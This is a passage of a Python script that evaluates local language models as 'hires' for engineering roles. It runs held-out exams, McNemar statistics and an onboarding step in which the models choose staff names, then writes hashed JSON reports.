        )
        if all_done:
            print(f"[R1] All tasks cached for {cid} ({roles_for_cid})", flush=True)
            continue
        print(f"\n[R1] Loading {cid} ({v['size_bytes']/(1024**3):.2f}GB, family={v['family']}, roles={roles_for_cid}) ...", flush=True)
        with LocalLlamaRunner(Path(v["gguf_path"]), cid=cid, chat_template=_runner_template_for(cid)) as runner:
            for role in roles_for_cid:
                for t in tasks[role]["round1"]:
                    tk = task_ckpt_key(role, cid, t["id"])
                    if tk in ckpt and not str(ckpt[tk].get("response_excerpt", "")).startswith("__OLLAMA_ERROR__"):
                        print(f"   [{role}] {t['id']}: CACHED pass={ckpt[tk]['pass']} score={ckpt[tk]['score']}", flush=True)
                        continue
                    max_tok = 480 if "deepseek" in cid else (195 if t["kind"] == "prose" else 240)
                    resp, dt = runner.chat(t["prompt"], max_tokens=max_tok, temperature=0.0, timeout=540)
                    if resp.startswith("__OLLAMA_ERROR__"):
                        resp, dt2 = runner.chat(t["prompt"], max_tokens=max_tok, temperature=0.0, timeout=540)
                        dt = round(dt + dt2, 3)
                    g = grade_task(t, resp)
                    print(f"   [{role}] {t['id']}: pass={g['pass']} score={g['score']} dt={dt}s notes={g.get('notes', g.get('violations', []))[:1]}", flush=True)
                    if not resp.startswith("__OLLAMA_ERROR__"):
                        ckpt[tk] = {
                            "task_id": t["id"],
                            "kind": t["kind"],
                            "pass": bool(g["pass"]),
                            "score": float(g["score"]),
                            "em_dashes": int(g.get("em_dashes", 0)),
                            "latency_s": dt,
                            "details": g,
                            "response_excerpt": strip_think_blocks(resp)[:400],
                        }
                        ENG_R1_CHECKPOINT.write_text(json.dumps(ckpt, indent=2) + "\n", encoding="utf-8")

    r1_results: Dict[str, List[Dict[str, Any]]] = {}
    selected_finalists: Dict[str, List[Dict[str, Any]]] = {}

    for role in ("eng_sys", "eng_ml", "eng_sec", "eng_ui"):
        r1_results[role] = []
        role_tasks = tasks[role]["round1"]
        for cid in resolved_roles[role]:
            v = vet["candidates"][cid]
            tag = v["ollama_tag"]
            task_outcomes = [ckpt[task_ckpt_key(role, cid, t["id"])] for t in role_tasks]
            pass_cnt = sum(1 for x in task_outcomes if x["pass"])
            mean_sc = round(sum(x["score"] for x in task_outcomes) / max(1, len(task_outcomes)), 2)
            mean_dt = round(sum(x["latency_s"] for x in task_outcomes) / max(1, len(task_outcomes)), 2)
            tot_em = sum(x["em_dashes"] for x in task_outcomes)
            r1_results[role].append({
                "candidate": {
                    "id": cid,
                    "hf_repo": v["hf_repo"],
                    "family": v["family"],
                    "license": v["license"],
                    "param_label": v["param_label"],
                    "quant": v["quant"],
                    "ollama_tag": tag,
                    "gguf_path": v["gguf_path"],
                    "gguf_sha384": v["sha384"],
                },
                "pass_count": pass_cnt,
                "n_tasks": len(task_outcomes),
                "mean_score": mean_sc,
                "mean_latency_s": mean_dt,
                "total_em_dashes": tot_em,
                "tasks": task_outcomes,
            })

        # Select Top 2 DISTINCT vendor families
        ranked = sorted(
            r1_results[role],
            key=lambda x: (x["pass_count"], x["mean_score"], -x["total_em_dashes"], -x["mean_latency_s"]),
            reverse=True,
        )
        picked: List[Dict[str, Any]] = []
        used_families: set[str] = set()
        for row in ranked:
            fam = row["candidate"]["family"]
            if fam not in used_families:
                picked.append({
                    "candidate_id": row["candidate"]["id"],
                    "family": fam,
                    "hf_repo": row["candidate"]["hf_repo"],
                    "ollama_tag": row["candidate"]["ollama_tag"],
                    "r1_pass_count": row["pass_count"],
                    "r1_mean_score": row["mean_score"],
                })
                used_families.add(fam)
            if len(picked) == 2:
                break
        selected_finalists[role] = picked
        print(f"[R1:{role}] SELECTED TOP 2 CROSS-FAMILY: {[p['candidate_id'] + '(' + p['family'] + ')' for p in picked]}", flush=True)

    report: Dict[str, Any] = {
        "schema": "nuclide-eng-round1-report/v1.0",
        "timestamp_utc": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "recruiter": "Marianne Moore",
        "preregistration_sha384": prereg["receipt_sha384"],
        "runtime_compatibility_swaps": swaps,
        "round1_results": r1_results,
        "selected_finalists": selected_finalists,
        "constitutional": constitutional_metadata(),
    }
    report["receipt_sha384"] = canonical_sha384(report)
    ENG_R1_REPORT.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")
    print(f"[R1] Sealed {ENG_R1_REPORT} (SHA-384: {report['receipt_sha384'][:16]}...)", flush=True)
    return report


# =============================================================================
# Stage 3: Course Training, Optional F16 LoRA, Held-Out Exams, Onboarding & HQ Recall
# =============================================================================
FALLBACK_ENG_NAMES = [
    ("Devon Brooks", "Measure first, bound every state transition, verify under ASan."),
    ("Priya Nair", "Zero-heap kernels never apologize at runtime."),
    ("Caleb Foster", "Exact denominators, zero invented thresholds, honest p-values."),
    ("Hannah Lind", "Every calibration claim answers to held-out data."),
    ("Marcus Vance", "Static scans screen; runtime interposition enforces."),
    ("Tessa Morales", "Fail closed on malformed input and seal every chain."),
    ("Eliot Park", "Zero CDN, zero inline style, pixel parity across desktops."),
    ("Claire Bennett", "Accessible geometry first; every interface stays verifiable."),
]


def _parse_staff_identity(raw: str, used_names: set[str], fallback_idx: int) -> Tuple[str, str]:
    clean = strip_think_blocks(raw).replace("\u2014", "-")
    m_name = re.search(r"NAME\s*:\s*([A-Z][a-z]+(?:\s+[A-Z][a-z]+){1,2})", clean)
    m_motto = re.search(r"MOTTO\s*:\s*([^\n]+)", clean)
    name = m_name.group(1).strip() if m_name else ""
    motto = m_motto.group(1).strip().strip('"').strip("'") if m_motto else ""
    if not name or name.lower() in used_names or any(bad in name.lower() for bad in ("assistant", "model", "ai", "nuclide", "gem", "qwen", "llama", "gemma", "granite", "phi", "deepseek", "coder")):
        name, fb_motto = FALLBACK_ENG_NAMES[fallback_idx % len(FALLBACK_ENG_NAMES)]
        if not motto:
            motto = fb_motto
    if not motto or len(motto) < 10 or any(p.search(motto) for _, p in BANNED_PROSE_PATTERNS):
        motto = FALLBACK_ENG_NAMES[fallback_idx % len(FALLBACK_ENG_NAMES)][1]
    used_names.add(name.lower())
    return name, motto[:140]


def _build_hired_modelfile(
    *,
    tag: str,
    gguf_path: Path,
    system_prompt: str,
    base_tag_for_template: str,
    fallback_tpl: Optional[str] = None,
) -> Path:
    # Only emit an explicit Go TEMPLATE when the GGUF lacks a working embedded Jinja chat_template
    tpl_block = ""
    if fallback_tpl in EXPLICIT_TEMPLATES:
        tpl_block = EXPLICIT_TEMPLATES[fallback_tpl]
    elif "opencoder" in base_tag_for_template or "yi-coder" in base_tag_for_template:
        tpl_block = EXPLICIT_TEMPLATES["chatml"]

    mf_text = (
        f"FROM {gguf_path}\n"
        f"{tpl_block}"
        f'SYSTEM """{system_prompt}"""\n'
        "PARAMETER temperature 0.0\n"
        "PARAMETER num_ctx 2048\n"
    )
    mf_path = HIRING_ROOT / f"Modelfile.{tag.replace(':', '_')}"
    mf_path.write_text(mf_text, encoding="utf-8")
    r = subprocess.run(["ollama", "create", tag, "-f", str(mf_path)], capture_output=True, text=True)
    if r.returncode != 0:
        raise RuntimeError(f"ollama create {tag} failed: {r.stderr or r.stdout}")
    return mf_path


def stage_train_and_graduate(f16_lora_report_path: Optional[Path] = None) -> Dict[str, Any]:
    vet = json.loads(ENG_VET_RECEIPT.read_text(encoding="utf-8"))
    r1 = json.loads(ENG_R1_REPORT.read_text(encoding="utf-8"))
    tasks = build_tasks()

    lora_info: Optional[Dict[str, Any]] = None
    if f16_lora_report_path and f16_lora_report_path.is_file():
        lora_info = json.loads(f16_lora_report_path.read_text(encoding="utf-8"))

    used_names = set(EXISTING_STAFF_NAMES)
    hired_roster: Dict[str, List[Dict[str, Any]]] = {r: [] for r in ("eng_sys", "eng_ml", "eng_sec", "eng_ui")}
    tot_before = 0
    tot_after = 0
    tot_items = 0
    tot_wins = 0
    tot_regs = 0
    ho_before = 0
    ho_after = 0
    ho_items = 0
    ho_wins = 0
    ho_regs = 0
    fallback_idx = 0

    grad_ckpt: Dict[str, Dict[str, Any]] = {}
    if ENG_GRAD_CHECKPOINT.is_file():
        try:
            grad_ckpt = json.loads(ENG_GRAD_CHECKPOINT.read_text(encoding="utf-8"))
        except Exception:
            grad_ckpt = {}

    for role in ("eng_sys", "eng_ml", "eng_sec", "eng_ui"):
        cfg = ROLE_CONFIG[role]
        course = ROLE_COURSES[role]
        ho_tasks = tasks[role]["heldout"]
        r1_tasks = tasks[role]["round1"]

        for slot_i, fin in enumerate(r1["selected_finalists"][role], start=1):
            cid = fin["candidate_id"]
            v = vet["candidates"][cid]
            spec = CANDIDATE_SPECS[cid]
            stock_tag = v["ollama_tag"]
            hired_tag = f"{cfg['tag_prefix']}-{slot_i}:latest"
            num_pred = 560 if "deepseek" in cid else 320
            if hired_tag in grad_ckpt:
                rec = grad_ckpt[hired_tag]
                print(f"[GRAD:{role}:{hired_tag}] Resuming cached graduation ({rec['staff_name']})", flush=True)
                used_names.add(rec["staff_name"].lower())
                b_r1_a = rec["before_round1"]
                a_r1_a = rec["after_round1"]
                b_ho_a = rec["before_heldout"]
                a_ho_a = rec["after_heldout"]
                w_8 = rec["paired_8task_mcnemar"]["wins_01"]
                l_8 = rec["paired_8task_mcnemar"]["regressions_10"]
                w_ho = rec["heldout_only_discordant"]["wins_01"]
                l_ho = rec["heldout_only_discordant"]["regressions_10"]
                tot_before += b_r1_a["pass_count"] + b_ho_a["pass_count"]
                tot_after += a_r1_a["pass_count"] + a_ho_a["pass_count"]
                tot_items += b_r1_a["n_tasks"] + b_ho_a["n_tasks"]
                tot_wins += w_8
                tot_regs += l_8
                ho_before += b_ho_a["pass_count"]
                ho_after += a_ho_a["pass_count"]
                ho_items += b_ho_a["n_tasks"]
                ho_wins += w_ho
                ho_regs += l_ho
                hired_roster[role].append(rec)
                fallback_idx += 1
                continue

            # Locate Before R1 outcomes from Round-1 report
            r1_row = next(x for x in r1["round1_results"][role] if x["candidate"]["id"] == cid)
            before_r1_tasks = r1_row["tasks"]

            # 1) Stock (Before) Disjoint Held-Out Final Exam via LocalLlamaRunner
            print(f"\n[GRAD:{role}:{hired_tag}] Stock BEFORE Held-Out Exam on {cid} ...", flush=True)
            before_ho_tasks: List[Dict[str, Any]] = []
            with LocalLlamaRunner(Path(v["gguf_path"]), cid=cid, chat_template=_runner_template_for(cid)) as stock_runner:
                for t in ho_tasks:
                    max_tok = 480 if "deepseek" in cid else (195 if t["kind"] == "prose" else 240)
                    resp, dt = stock_runner.chat(t["prompt"], max_tokens=max_tok, temperature=0.0, timeout=540)
                    g = grade_task(t, resp)
                    print(f"   BEFORE {t['id']}: pass={g['pass']} score={g['score']} dt={dt}s", flush=True)
                    before_ho_tasks.append({
                        "task_id": t["id"],
                        "kind": t["kind"],
                        "pass": bool(g["pass"]),
                        "score": float(g["score"]),
                        "em_dashes": int(g.get("em_dashes", 0)),
                        "latency_s": dt,
                        "details": g,
                        "response_excerpt": strip_think_blocks(resp)[:360],
                    })

            # 2) Build Trained Hired Model (use weight-level F16 LoRA GGUF if matched!)
            gguf_to_use = Path(v["gguf_path"])
            training_method = f"{course['course_name']} (Zero-Exemplar-Bleed System Architecture)"
            weight_lora_meta: Dict[str, Any] = {"enabled": False}
            if lora_info and lora_info.get("candidate_id") == cid and Path(lora_info["out_gguf"]).is_file():
                gguf_to_use = Path(lora_info["out_gguf"])
                training_method = (
                    f"{course['course_name']} + PyTorch AVX-512 Rank-{lora_info['rank']} LoRA "
                    f"Merged at Mixed-Precision Q4_0+F16 ({lora_info['patched_tensors']} tensors)"
                )
                weight_lora_meta = {
                    "enabled": True,
                    "hf_pytorch_id": lora_info["hf_pytorch_id"],
                    "patched_tensors": lora_info["patched_tensors"],
                    "q4_0_cos_retention": lora_info["f14_q4_0_mean_cos"],
                    "f16_cos_retention": lora_info["f14_f16_mean_cos"],
                    "train_ce_start": lora_info["train_ce_start"],
                    "train_ce_end": lora_info["train_ce_end"],
                    "out_gguf_path": lora_info["out_gguf"],
                    "out_gguf_sha384": lora_info["out_gguf_sha384"],
                    "lora_report_sha384": lora_info["receipt_sha384"],
                }

            mf_path = _build_hired_modelfile(
                tag=hired_tag,
                gguf_path=gguf_to_use,
                system_prompt=course["system_prompt"],
                base_tag_for_template=stock_tag,
                fallback_tpl=spec.get("fallback_template"),
            )

            # 3) Trained (After) Round-1 Re-Check + Disjoint Held-Out Graduation Exam + Onboarding via LocalLlamaRunner
            print(f"[GRAD:{role}:{hired_tag}] Trained AFTER Exam (R1 + Held-Out + Onboarding) ...", flush=True)
            after_r1_tasks: List[Dict[str, Any]] = []
            after_ho_tasks: List[Dict[str, Any]] = []
            with LocalLlamaRunner(gguf_to_use, cid=cid, chat_template=_runner_template_for(cid)) as trained_runner:
                for t in r1_tasks:
                    max_tok = 480 if "deepseek" in cid else (195 if t["kind"] == "prose" else 240)
                    resp, dt = trained_runner.chat(t["prompt"], system_prompt=course["system_prompt"], max_tokens=max_tok, temperature=0.0, timeout=540)
                    g = grade_task(t, resp)
                    print(f"   AFTER R1 {t['id']}: pass={g['pass']} score={g['score']} dt={dt}s", flush=True)
                    after_r1_tasks.append({
                        "task_id": t["id"],
                        "kind": t["kind"],
                        "pass": bool(g["pass"]),
                        "score": float(g["score"]),
                        "em_dashes": int(g.get("em_dashes", 0)),
                        "latency_s": dt,
                        "details": g,
                        "response_excerpt": strip_think_blocks(resp)[:360],
                    })

                for t in ho_tasks:
                    max_tok = 480 if "deepseek" in cid else (195 if t["kind"] == "prose" else 240)
                    resp, dt = trained_runner.chat(t["prompt"], system_prompt=course["system_prompt"], max_tokens=max_tok, temperature=0.0, timeout=540)
                    g = grade_task(t, resp)
                    print(f"   AFTER HO {t['id']}: pass={g['pass']} score={g['score']} dt={dt}s", flush=True)
                    after_ho_tasks.append({
                        "task_id": t["id"],
                        "kind": t["kind"],
                        "pass": bool(g["pass"]),
                        "score": float(g["score"]),
                        "em_dashes": int(g.get("em_dashes", 0)),
                        "latency_s": dt,
                        "details": g,
                        "response_excerpt": strip_think_blocks(resp)[:360],
                    })

                # 4) Onboarding: Ask Staff Name + Desk Motto AND Live KC HQ Recall Check
                name_resp, _ = trained_runner.chat(
                    (
                        f"Welcome to Nuclide Research as our newly hired {cfg['title']}! "
                        "For our official staff directory, pick a realistic human first and last name for yourself "
                        "(distinct from Lena Cho, Aria Chen, Nora Hale, Miles Bennett, Sam Reed, Owen Mercer, Harriet Cross, Julian Aldridge) "
                        "and a short 8 to 14 word engineering desk motto (zero em dashes, zero hype). "
                        "Reply in EXACTLY two lines:\nNAME: <First Last>\nMOTTO: <motto>"
                    ),
                    system_prompt=course["system_prompt"],
                    max_tokens=110,
                    temperature=0.3,
                    timeout=180,
                )
                staff_name, desk_motto = _parse_staff_identity(name_resp, used_names, fallback_idx)
                fallback_idx += 1

                hq_resp, hq_dt = trained_runner.chat(
                    "Quick onboarding check from Marianne Moore: What is the exact street address of Nuclide Research HQ?",
                    system_prompt=course["system_prompt"],
                    max_tokens=90,
                    temperature=0.0,
                    timeout=180,
                )
                hq_clean = strip_think_blocks(hq_resp)
                hq_ok = all(tok in hq_clean.lower() for tok in ("3514", "202", "kansas city", "64111"))
                print(f"   ONBOARD {hired_tag}: name='{staff_name}' | HQ_recall={hq_ok} ({hq_dt}s)", flush=True)

            # Paired McNemar counts
            w_r1 = sum(1 for b, a in zip(before_r1_tasks, after_r1_tasks) if (not b["pass"]) and a["pass"])
            l_r1 = sum(1 for b, a in zip(before_r1_tasks, after_r1_tasks) if b["pass"] and (not a["pass"]))
            w_ho = sum(1 for b, a in zip(before_ho_tasks, after_ho_tasks) if (not b["pass"]) and a["pass"])
            l_ho = sum(1 for b, a in zip(before_ho_tasks, after_ho_tasks) if b["pass"] and (not a["pass"]))
            w_8 = w_r1 + w_ho
            l_8 = l_r1 + l_ho

            def _agg(tlist: List[Dict[str, Any]]) -> Dict[str, Any]:
                return {
                    "pass_count": sum(1 for x in tlist if x["pass"]),
                    "n_tasks": len(tlist),
                    "mean_score": round(sum(x["score"] for x in tlist) / max(1, len(tlist)), 2),
                    "em_dashes": sum(x["em_dashes"] for x in tlist),
                    "mean_latency_s": round(sum(x["latency_s"] for x in tlist) / max(1, len(tlist)), 2),
                }

            b_r1_a = _agg(before_r1_tasks)
            a_r1_a = _agg(after_r1_tasks)
            b_ho_a = _agg(before_ho_tasks)
            a_ho_a = _agg(after_ho_tasks)

            tot_before += b_r1_a["pass_count"] + b_ho_a["pass_count"]
            tot_after += a_r1_a["pass_count"] + a_ho_a["pass_count"]
            tot_items += b_r1_a["n_tasks"] + b_ho_a["n_tasks"]
            tot_wins += w_8
            tot_regs += l_8

            ho_before += b_ho_a["pass_count"]
            ho_after += a_ho_a["pass_count"]
            ho_items += b_ho_a["n_tasks"]
            ho_wins += w_ho
            ho_regs += l_ho

            hired_entry = {
                "staff_name": staff_name,
                "desk_motto": desk_motto,
                "role_code": role,
                "role_title": cfg["title"],
                "department": cfg["department"],
                "reports_to": cfg["reports_to"],
                "candidate_id": cid,
                "hired_ollama_tag": hired_tag,
                "modelfile_path": str(mf_path),
                "hf_repo": v["hf_repo"],
                "family": v["family"],
                "license": v["license"],
                "param_label": v["param_label"],
                "quant": v["quant"],
                "gguf_sha384": weight_lora_meta.get("out_gguf_sha384") or v["sha384"],
                "training_method": training_method,
                "weight_f16_lora": weight_lora_meta,
                "hq_recall_verified": hq_ok,
                "hq_recall_latency_s": hq_dt,
                "hq_recall_excerpt": hq_clean[:180],
                "before_round1": b_r1_a,
                "after_round1": a_r1_a,
                "before_heldout": b_ho_a,
                "after_heldout": a_ho_a,
                "paired_8task_mcnemar": {"wins_01": w_8, "regressions_10": l_8, "exact_p": exact_mcnemar_p(w_8, l_8)},
                "heldout_only_discordant": {"wins_01": w_ho, "regressions_10": l_ho, "exact_p": exact_mcnemar_p(w_ho, l_ho)},
                "after_heldout_tasks": after_ho_tasks,
            }
            hired_roster[role].append(hired_entry)
            grad_ckpt[hired_tag] = hired_entry
            ENG_GRAD_CHECKPOINT.write_text(json.dumps(grad_ckpt, indent=2) + "\n", encoding="utf-8")

    dossier: Dict[str, Any] = {
        "schema": "nuclide-eng-hiring-dossier/v1.0",
        "timestamp_utc": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "recruiter": "Marianne Moore",
        "headquarters": NUCLIDE_HQ_ADDRESS,
        "preload_vet_sha384": vet["receipt_sha384"],
        "round1_report_sha384": r1["receipt_sha384"],
        "hired_roster": hired_roster,
        "cohort_paired_summary": {
            "total_paired_items": tot_items,
            "before_pass_total": tot_before,
            "after_pass_total": tot_after,
            "wins_01": tot_wins,
            "regressions_10": tot_regs,
            "exact_mcnemar_p": exact_mcnemar_p(tot_wins, tot_regs),
        },
        "heldout_paired_summary": {
            "total_heldout_items": ho_items,
            "before_pass_total": ho_before,
            "after_pass_total": ho_after,
            "wins_01": ho_wins,
            "regressions_10": ho_regs,
            "exact_mcnemar_p": exact_mcnemar_p(ho_wins, ho_regs),
        },
        "constitutional": constitutional_metadata(),
    }
    dossier["receipt_sha384"] = canonical_sha384(dossier)
    ENG_DOSSIER_PATH.write_text(json.dumps(dossier, indent=2) + "\n", encoding="utf-8")
    print(f"\n[GRAD] Sealed {ENG_DOSSIER_PATH} (SHA-384: {dossier['receipt_sha384'][:16]}...)", flush=True)
    print(f"[GRAD] Held-out: {ho_before}/{ho_items} -> {ho_after}/{ho_items} (+{ho_wins}:-{ho_regs}, p={dossier['heldout_paired_summary']['exact_mcnemar_p']})", flush=True)
    print(f"[GRAD] 8-task paired: {tot_before}/{tot_items} -> {tot_after}/{tot_items} (+{tot_wins}:-{tot_regs}, p={dossier['cohort_paired_summary']['exact_mcnemar_p']})", flush=True)
    return dossier


def main() -> int:
    mode = sys.argv[1] if len(sys.argv) > 1 else "all"
    if mode == "vet":
        stage_download_and_vet()
        return 0
    if mode == "interview":
        stage_preregister_and_interview()
        return 0
    if mode == "graduate":
        lora_path = Path(sys.argv[2]) if len(sys.argv) > 2 else None
        stage_train_and_graduate(f16_lora_report_path=lora_path)
        return 0
    if mode == "all":
        stage_download_and_vet()
        stage_preregister_and_interview()
        stage_train_and_graduate()
        return 0
    raise SystemExit(f"Usage: {sys.argv[0]} [vet|interview|graduate [lora_report.json]|all]")


if __name__ == "__main__":
    raise SystemExit(main())
